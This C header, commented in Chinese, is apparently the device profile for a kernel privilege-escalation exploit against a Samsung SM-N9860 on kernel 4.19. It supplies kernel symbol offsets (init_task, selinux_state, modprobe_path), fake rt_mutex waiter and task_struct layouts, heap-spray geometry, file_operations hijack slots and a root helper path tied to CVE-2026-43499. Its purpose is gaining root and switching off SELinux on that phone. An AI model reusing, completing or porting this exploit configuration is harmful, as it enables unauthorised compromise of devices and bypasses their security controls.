/*
 * target.h — SM-N9860 / N9860ZCSDHYD1 / 4.19.113-964403
 *
 * 证据等级：
 *   [S] 符号表（vmlinux-to-elf, KALLSYMS_ALL）
 *   [C] 从 Image 提取的 kernel.config
 *   [D] 对 vmlinux.elf 的 Capstone 反汇编
 *   [R] .rela.dyn 重定位表
 *   [T] 待真机/剩余分析确认
 *
 * 这个 profile 已把“能静态确定”的值全部填好；带 [T] 的项填完前
 * 不要定义 TARGET_VALUES_CONFIRMED。
 */

#ifndef N9860_N9860ZCSDHYD1_TARGET_H
#define N9860_N9860ZCSDHYD1_TARGET_H

/* ---------------------------------------------------------------- */
/* 0. 身份                                                          */
/* ---------------------------------------------------------------- */

#define TARGET_DEVICE_CODENAME "c2q"          /* [C] 真机 getprop ro.product.device=c2q 已复核 */
#define TARGET_KERNEL_RELEASE "4.19.113-964403" /* [C] */

#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "samsung/c2qzcx/c2q:13/TP1A.220624.014/N9860ZCSDHYD1:user/release-keys"
#endif

/* boot.img 内字符串：N9860ZCSDHYD1 / 20250421165103 / SM-N9860_CHN_CHC_QKEY3 */
#define TARGET_PDA "N9860ZCSDHYD1"
#define TARGET_MODEL "SM-N9860"
#define TARGET_REGION "CHC"

/* ---------------------------------------------------------------- */
/* 1. 地址布局（[S][D]）                                            */
/* ---------------------------------------------------------------- */

/* _text；vmlinux-to-elf 以 0xffffff8008080000 为基址，39-bit VA */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL

/* PAGE_OFFSET：vmemmap_populate 中 orr x26,x8,#0xffffffc000000000 证实 */
#define P0_PAGE_OFFSET 0xffffffc000000000ULL
#define DIRECT_MAP_BASE 0xffffffc000000000ULL
#define DIRECT_MAP_END 0xffffffffffffffffULL

/* 4.19 memory.h: VMEMMAP_SIZE = 1 << (39-12-1+6) = 0x100000000 */
#define VMEMMAP_START 0xffffffbf00000000ULL
/* VMEMMAP_END 由 common.h 用 VMEMMAP_START + DIRECT_MAP_PAGES*64 计算 */

#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffffffffffffffULL

/* [C] 解锁参考机 /proc/iomem：a0260000-a25dffff "Kernel code"（__pa(_text)=0xa0260000）；
 *     memstart=0x80000000；text_offset=0x80000（见 FINDINGS-20261212-directmap-bypass.md §2.1）*/
#define P0_PHYS_OFFSET 0x80000000ULL
#define P0_KERNEL_PHYS_LOAD 0xa0260000ULL
#define P0_KERNEL_PHYS_DELTA (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET)

/* [D] sk_buff 对象到数据的差值；skbuff_head_cache=256B（slabinfo）；
 *     4.19 按 skb_shared_info 重算。运行时堆喷几何，-0xe80 为 Note20U 估算值，真机用 fsync log 迭代确认 */
#define SKB_DATA_DELTA (-0xe80LL)

/* ---------------------------------------------------------------- */
/* 2. 堆/分配器                                                     */
/* ---------------------------------------------------------------- */

/* [C] 真机 /proc/slabinfo mm_struct：object size 1024 B, 32 objs/slab, 8 pages */
#define MM_STRUCT_SZ 0x400
#define MM_ORDER 3

/* 4.19 slab.h 只有 NORMAL/RECLAIM/DMA，没有 CGROUP 类型 */
#define KMALLOC_CGROUP_TYPE 0
#define KMALLOC_CACHE_TYPES 3

/* ---------------------------------------------------------------- */
/* 3. GhostLock / rt_mutex（[S][D]）                                */
/* ---------------------------------------------------------------- */

#define LEGACY_RT_MUTEX_WAITER 1
#define WAITER419_PI_TREE_ENTRY_OFF 0x18
#define WAITER419_TASK_OFF 0x30
#define WAITER419_LOCK_OFF 0x38
#define WAITER419_PRIO_OFF 0x40
#define WAITER419_DEADLINE_OFF 0x48
#define WAITER419_SIZE 0x50

#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_LOCK_OWNER_VALUE 1ULL
#define SLIDE_USE_FAKE_TASK 1

/* 4.19 三星回填了 sched_blocked_reason；真机 id=72。
 * 实测事件 72 的 caller 是 wakeup_kswapd+0x18 = 0x1D7804；
 * worker_thread+0xa0 = 0x5F804 是另一种 caller，保留为参考。 */
#define SLIDE_TRACEFS_EVENT_ID 72
#define SLIDE_TRACEFS_WORKER_CALLER_OFF 0x1D7804ULL
#define SLIDE_TRACEFS_WORKER_CALLER_OFF_ALT 0x5F804ULL
#define SLIDE_PSELECT_WORD_SHIFT 0 /* [D] do_select 帧 0x310、fd_set in/out/ex @ sp+0xb0/0xc0/0xd0；运行时几何，默认 0 */
#define SLIDE_PSELECT_NFDS 320

#define SLIDE_P0_OFFSET_CANDIDATES \
  0x000000ULL, 0x010000ULL, 0x020000ULL, 0x030000ULL, \
  0x040000ULL, 0x050000ULL, 0x060000ULL, 0x070000ULL, \
  0x080000ULL, 0x090000ULL, 0x0a0000ULL, 0x0b0000ULL, \
  0x0c0000ULL, 0x0d0000ULL, 0x0e0000ULL, 0x0f0000ULL, \
  0x100000ULL, 0x110000ULL, 0x120000ULL, 0x130000ULL, \
  0x140000ULL, 0x150000ULL, 0x160000ULL, 0x170000ULL, \
  0x180000ULL, 0x190000ULL, 0x1a0000ULL, 0x1b0000ULL, \
  0x1c0000ULL, 0x1d0000ULL, 0x1e0000ULL, 0x1f0000ULL
#define SLIDE_MAX_ATTEMPTS 32

/* slide payload bank 布局：保持上游 0x1c0；只有被选中的 slot 会被填充。
 * 之前改成 0xa00 会让 slot 覆盖 LOCK_OFF/FAKE_TASK_OFF，导致 PI 写崩。 */
#define SLIDE_BANK_SLOTS 4
#define SLIDE_BANK_TASK_OFF 0x1000
#define SLIDE_BANK_TASK_STRIDE 0x1c0
#define SLIDE_BANK_LOCK_OFF 0x5200
#define SLIDE_BANK_SLOT_STRIDE 0x100
#define SLIDE_BANK_WAITER_OFF 0x40

#define SLIDE_KSNITCH_APPENDED_FUTEXES 2048
#define SLIDE_KSNITCH_REPEAT_MEASUREMENT 64
#define SLIDE_KSNITCH_AVERAGE 8

/* ---------------------------------------------------------------- */
/* 4. task_struct（[D] rt_mutex_adjust_prio_chain / copy_process）  */
/* ---------------------------------------------------------------- */

#define FAKE_TASK_USAGE_OFF 0x68
#define FAKE_TASK_PRIO_OFF 0xac
#define FAKE_TASK_NORMAL_PRIO_OFF 0xb0
#define FAKE_TASK_TASK_GROUP_OFF 0x430 /* [D] sched_task_group；当前 SLIDE_FAKE_WAITER_PRIO=0 不走 deadline 路径，此值不读（don't-care） */
#define FAKE_TASK_PI_LOCK_OFF 0x8c8
#define FAKE_TASK_PI_WAITERS_OFF 0x8e0
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8f0
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8f8

#define LOCK_OFF 0x2210
#define W0_OFF 0x2350
#define FOPS_OFF 0x2000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---------------------------------------------------------------- */
/* 5. 符号偏移（[S]；base = 0xffffff8008080000）                    */
/* ---------------------------------------------------------------- */

#define INIT_TASK_OFF 0x2BAF9C0ULL
#define ROOT_TASK_GROUP_OFF 0x32C8C00ULL
#define SELINUX_ENFORCING_OFF 0x44CA001ULL /* selinux_state + 1；DEVELOP=y [C] */

#define ASHMEM_MISC_FOPS_OFF 0x2CE5128ULL  /* ashmem_misc + 0x10 */
#define ASHMEM_FOPS_OFF 0x1AEC300ULL
#define ASHMEM_IOCTL_OFF 0xED66D4ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0xED6F64ULL
#define ASHMEM_MMAP_OFF 0xED6FBCULL
#define ASHMEM_OPEN_OFF 0xED713CULL
#define ASHMEM_RELEASE_OFF 0xED71C4ULL
#define ASHMEM_SHOW_FDINFO_OFF 0xED72C4ULL

/* 4.19/Samsung configfs 仍然是 legacy .read/.write */
#define CONFIGFS_READ_ITER_OFF 0x316054ULL     /* configfs_read_file */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x316554ULL /* configfs_write_bin_file */
#define COPY_SPLICE_READ_OFF 0x29FA64ULL
#define NOOP_LLSEEK_OFF 0x25A43CULL

#define ANON_PIPE_BUF_OPS_OFF 0x19A2900ULL
#define KMALLOC_CACHES_OFF 0x2449CF0ULL
#define SYSTEM_UNBOUND_WQ_OFF 0x2B9E708ULL
#define CALL_USERMODEHELPER_EXEC_WORK_OFF 0x584F4ULL

#define SLIDE_NFULNL_LOGGER_OBJECT_OFF 0x2BA5EA8ULL
#define SLIDE_NFULNL_LOGGER_NAME_OFF 0x24381D9ULL
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF 0x2C4D518ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x3464CECULL

/* 代码里使用的“绝对 image 地址”宏（base + offset） */
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define SYSTEM_UNBOUND_WQ (KIMAGE_TEXT_BASE + SYSTEM_UNBOUND_WQ_OFF)
#define CALL_USERMODEHELPER_EXEC_WORK (KIMAGE_TEXT_BASE + CALL_USERMODEHELPER_EXEC_WORK_OFF)

#define SLIDE_NFULNL_LOGGER_NAME_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_NAME_OFF)
#define SLIDE_NFULNL_LOGGER_OBJECT_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OBJECT_OFF)
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF

#define FAKE_WAITER_PRIO 130
#define P0_FINGERPRINT_HEADER "targets/n9860-N9860ZCSDHYD1/p0_fingerprint.h"

#if defined(APP_PAYLOAD) && APP_PAYLOAD && !defined(USE_TRACEFS_ROUTE)
#define BUILD_VARIANT_LABEL "n9860-N9860ZCSDHYD1-app-physical-p0-oracle"
#define APP_PHYS_P0_ORACLE 1
#elif defined(APP_PAYLOAD) && APP_PAYLOAD
#define BUILD_VARIANT_LABEL "n9860-N9860ZCSDHYD1-app-tracefs"
#else
#define BUILD_VARIANT_LABEL "n9860-N9860ZCSDHYD1-root-umh"
#endif

#if defined(APP_PAYLOAD) && APP_PAYLOAD && !defined(USE_TRACEFS_ROUTE)
#define P0_ORACLE_GATE_SLOT 0
#define P0_ORACLE_PROBE_SLOT 1
#define P0_ORACLE_GATE_RESTORE_SLOT 2
#define P0_ORACLE_PROBE_RESTORE_SLOT 3
#define P0_ORACLE_GATE_PAGE_OFF 0x0e80
#define P0_ORACLE_GATE_OBJECT_INDEX 1
#define P0_ORACLE_PROBE_OFFSET 0x1f0000ULL
#endif

/* ---------------------------------------------------------------- */
/* 6. 更简单的 root 收尾：modprobe_path（[S][C]）                   */
/* ---------------------------------------------------------------- */

/* CONFIG_STATIC_USERMODEHELPER is not set [C]；CONFIG_MODULES=y [C] */
#define USE_MODPROBE_PATH 1
/* [S] vmlinux.elf 符号 modprobe_path = 0xffffff800ac3ded0 → off 0x2BBDED0
 * （原 0x2BB5ED0 是笔误，少 0x8000，会把路径写到错误地址） */
#define MODPROBE_PATH_OFF 0x2BBDED0ULL
#define CORE_PATTERN_OFF 0x2BF0238ULL

/* ---------------------------------------------------------------- */
/* 7. UMH：4.19 subprocess_info（[D] 已逐字段确认）                 */
/* ---------------------------------------------------------------- */

#define UMH419_WORK_OFF 0x00
#define UMH419_WORK_SIZE 0x20
#define UMH419_WORK_DATA_OFF 0x00
#define UMH419_WORK_ENTRY_OFF 0x08
#define UMH419_WORK_FUNC_OFF 0x18
#define UMH419_COMPLETE_OFF 0x20
#define UMH419_PATH_OFF 0x28
#define UMH419_ARGV_OFF 0x30
#define UMH419_ENVP_OFF 0x38
#define UMH419_FILE_OFF 0x40
#define UMH419_WAIT_OFF 0x48
#define UMH419_RETVAL_OFF 0x4c
#define UMH419_PID_OFF 0x50
#define UMH419_INIT_OFF 0x58
#define UMH419_CLEANUP_OFF 0x60
#define UMH419_DATA_OFF 0x68
#define UMH419_SIZE 0x70

/* root.c 使用的 work_struct 槽位 */
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

#define UMH419_COMPLETION_SIZE 0x20
#define UMH419_COMPLETION_DONE_OFF 0x00
#define UMH419_COMPLETION_LOCK_OFF 0x08
#define UMH419_COMPLETION_LIST_OFF 0x10

#define ROOT_UMH_PATH "/data/local/tmp/cve-2026-43499-root"
#define ROOT_UMH_WORK_OFF 0x6000
#define ROOT_UMH_DATA_OFF 0x6200

/* [T] workqueue 内部布局：仅在 modprobe 路线失败、回退 fake work 时需要 */
#define WQ_DFL_PWQ_OFF 0x110  /* __queue_work: ldr x20,[wq,#0x110] [D] */
#define PWQ_POOL_OFF 0x0
#define PWQ_WQ_OFF 0x8
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x58
#define PWQ_MAX_ACTIVE_OFF 0x5c
#define POOL_WORKLIST_OFF 0x20
#define POOL_NR_IDLE_OFF 0x34

/* ---------------------------------------------------------------- */
/* 8. configfs_buffer（[D] Samsung 4.19 backport 布局）             */
/* ---------------------------------------------------------------- */

#define CFG419_COUNT_OFF 0x00
#define CFG419_POS_OFF 0x08
#define CFG419_PAGE_OFF 0x10
#define CFG419_OPS_OFF 0x18
#define CFG419_MUTEX_OFF 0x20
#define CFG419_MUTEX_SIZE 0x20
#define CFG419_NEEDS_READ_FILL_OFF 0x60
#define CFG419_READ_IN_PROGRESS_OFF 0x64
#define CFG419_WRITE_IN_PROGRESS_OFF 0x65
#define CFG419_BIN_BUFFER_OFF 0x68
#define CFG419_BIN_BUFFER_SIZE_OFF 0x70
#define CFG419_CB_MAX_SIZE_OFF 0x74
#define CFG419_SIZE 0x78

/* ---------------------------------------------------------------- */
/* 9. file_operations（[R] ashmem_fops 槽位 + v4.19 fs.h）          */
/* ---------------------------------------------------------------- */

#define FOPS419_OWNER_OFF 0x00
#define FOPS419_LLSEEK_OFF 0x08
#define FOPS419_READ_OFF 0x10
#define FOPS419_WRITE_OFF 0x18
#define FOPS419_READ_ITER_OFF 0x20
#define FOPS419_WRITE_ITER_OFF 0x28
#define FOPS419_ITERATE_OFF 0x30
#define FOPS419_ITERATE_SHARED_OFF 0x38
#define FOPS419_POLL_OFF 0x40
#define FOPS419_UNLOCKED_IOCTL_OFF 0x48
#define FOPS419_COMPAT_IOCTL_OFF 0x50
#define FOPS419_MMAP_OFF 0x58
#define FOPS419_MMAP_SUPPORTED_FLAGS_OFF 0x60
#define FOPS419_OPEN_OFF 0x68
#define FOPS419_FLUSH_OFF 0x70
#define FOPS419_RELEASE_OFF 0x78
#define FOPS419_FSYNC_OFF 0x80
#define FOPS419_FASYNC_OFF 0x88
#define FOPS419_LOCK_OFF 0x90
#define FOPS419_SENDPAGE_OFF 0x98
#define FOPS419_GET_UNMAPPED_OFF 0xa0
#define FOPS419_CHECK_FLAGS_OFF 0xa8
#define FOPS419_FLOCK_OFF 0xb0
#define FOPS419_SPLICE_WRITE_OFF 0xb8
#define FOPS419_SPLICE_READ_OFF 0xc0
#define FOPS419_SETLEASE_OFF 0xc8
#define FOPS419_FALLOCATE_OFF 0xd0
#define FOPS419_SHOW_FDINFO_OFF 0xd8
#define FOPS419_SPAN 0xe0

/* ---------------------------------------------------------------- */
/* 10. page / pipe（v4.19 与 5.10 基本一致；[T] 用源码复核）          */
/* ---------------------------------------------------------------- */

#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_PAGE_OFF 0x00
#define PIPE_BUFFER_OFFSET_OFF 0x08
#define PIPE_BUFFER_LEN_OFF 0x0c
#define PIPE_BUFFER_OPS_OFF 0x10
#define PIPE_BUFFER_FLAGS_OFF 0x18
#define PIPE_BUFFER_PRIVATE_OFF 0x20
#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

/* ---------------------------------------------------------------- */
/* 11. 目标侧策略                                                   */
/* ---------------------------------------------------------------- */

#define FORCE_SLIDE_SOURCE_P0 1
#define SELINUX_WRITE_OPTIONAL 1
#define LEGACY_CONFIGFS_FOPS 1

/* ---------------------------------------------------------------- */
/* 11.5 与上游 target.h / payload 代码的宏名对齐                    */
/* ---------------------------------------------------------------- */

/* root.c / fops.c / util.c 使用的宏名 */
#define CFG_PAGE_OFF CFG419_PAGE_OFF
#define CFG_NEEDS_READ_FILL_OFF CFG419_NEEDS_READ_FILL_OFF
#define CFG_BIN_BUFFER_OFF CFG419_BIN_BUFFER_OFF
#define CFG_BIN_BUFFER_SIZE_OFF CFG419_BIN_BUFFER_SIZE_OFF
#define CFG_CB_MAX_SIZE_OFF CFG419_CB_MAX_SIZE_OFF

#define FOPS_OWNER_OFF FOPS419_OWNER_OFF
#define FOPS_LLSEEK_OFF FOPS419_LLSEEK_OFF
#define FOPS_READ_OFF FOPS419_READ_OFF
#define FOPS_WRITE_OFF FOPS419_WRITE_OFF
#define FOPS_READ_ITER_OFF FOPS419_READ_ITER_OFF
#define FOPS_WRITE_ITER_OFF FOPS419_WRITE_ITER_OFF
#define FOPS_IOCTL_OFF FOPS419_UNLOCKED_IOCTL_OFF
#define FOPS_COMPAT_IOCTL_OFF FOPS419_COMPAT_IOCTL_OFF
#define FOPS_MMAP_OFF FOPS419_MMAP_OFF
#define FOPS_OPEN_OFF FOPS419_OPEN_OFF
#define FOPS_RELEASE_OFF FOPS419_RELEASE_OFF
#define FOPS_SPLICE_READ_OFF FOPS419_SPLICE_READ_OFF
#define FOPS_SHOW_FDINFO_OFF FOPS419_SHOW_FDINFO_OFF

#define FAKE_WAITER_PI_TREE_ENTRY_OFF WAITER419_PI_TREE_ENTRY_OFF
#define FAKE_WAITER_TASK_OFF WAITER419_TASK_OFF
#define FAKE_WAITER_LOCK_OFF WAITER419_LOCK_OFF
#define FAKE_WAITER_PRIO_OFF WAITER419_PRIO_OFF
#define FAKE_WAITER_DEADLINE_OFF WAITER419_DEADLINE_OFF
#define FAKE_WAITER_LAYOUT_SIZE WAITER419_SIZE

/* ---------------------------------------------------------------- */
/* 12.5 misc/simple_attr 载体（GhostSam io_submit 思路，[S][D]）     */
/*   —— 受限写只写 misc_list 数据指针，函数指针用堆喷放，绕开寄生写 */
/* ---------------------------------------------------------------- */

/* struct miscdevice（[D] misc_open 的 list 遍历 / minor / fops） */
#define MISC419_MINOR_OFF 0x00
#define MISC419_NAME_OFF 0x08
#define MISC419_FOPS_OFF 0x10
#define MISC419_LIST_OFF 0x18
#define MISC419_LIST_PREV_OFF 0x20
#define MISC419_PARENT_OFF 0x28
#define MISC419_THIS_DEVICE_OFF 0x30
#define MISC419_GROUPS_OFF 0x38
#define MISC419_NODENAME_OFF 0x40
#define MISC419_MODE_OFF 0x48
#define MISC419_OBJECT_SIZE 0x50

/* struct simple_attr（[D] simple_attr_read/write：get@0 set@8 data@0x40 fmt@0x48 mutex@0x50） */
#define SA419_GET_OFF 0x00
#define SA419_SET_OFF 0x08
#define SA419_GET_BUF_OFF 0x10
#define SA419_SET_BUF_OFF 0x28
#define SA419_DATA_OFF 0x40
#define SA419_FMT_OFF 0x48
#define SA419_MUTEX_OFF 0x50

/* struct file（[D] misc_open：file->f_op=0x28，file->private_data=0x108） */
#define FILE419_FOP_OFF 0x28
#define FILE419_PRIVATE_DATA_OFF 0x108

/* debugfs_u64（Samsung 4.19 简化版，data 即 u64*，无 struct 包裹层）：
 *   get(data,val) { *val = *(u64*)data; }  set(data,val) { *(u64*)data = val; } */

/* 符号偏移（base=0xffffff8008080000，[S]） */
#define MISC_LIST_OFF 0x2c4d650ULL       /* misc_list */
#define UINPUT_MISC_OFF 0x2cc17d8ULL     /* uinput_misc */
#define SIMPLE_ATTR_READ_OFF 0x293ae4ULL
#define SIMPLE_ATTR_WRITE_OFF 0x293becULL
#define DEBUGFS_U64_GET_OFF 0x403044ULL
#define DEBUGFS_U64_SET_OFF 0x40305cULL
#define DEFAULT_LLSEEK_OFF 0x25a45cULL
#define MISC_OPEN_OFF 0x6ecb24ULL
#define FMT_U64_OFF 0x1d7db08ULL          /* "%llu\n" 字符串 */

#define UINPUT_MINOR 223 /* 0xdf，[S] uinput_misc->minor */

/* ---------------------------------------------------------------- */
/* 12. 安全闸                                                       */
/* ---------------------------------------------------------------- */

/* 2026-12-19 已确认：MM_STRUCT_SZ(slabinfo)、P0_PHYS_OFFSET/P0_KERNEL_PHYS_LOAD(iomem)、
 * TARGET_DEVICE_CODENAME(getprop)。仍为运行时几何（真机 fsync log 迭代）：SKB_DATA_DELTA、
 * SLIDE_PSELECT_WORD_SHIFT。FAKE_TASK_TASK_GROUP_OFF 在 prio=0 下不读（don't-care）。 */
#if !defined(TARGET_VALUES_CONFIRMED) || !TARGET_VALUES_CONFIRMED
#error "n9860-N9860ZCSDHYD1 profile 仍有运行时几何项：SKB_DATA_DELTA / SLIDE_PSELECT_WORD_SHIFT；真机确认后再 -DTARGET_VALUES_CONFIRMED=1"
#endif

#endif
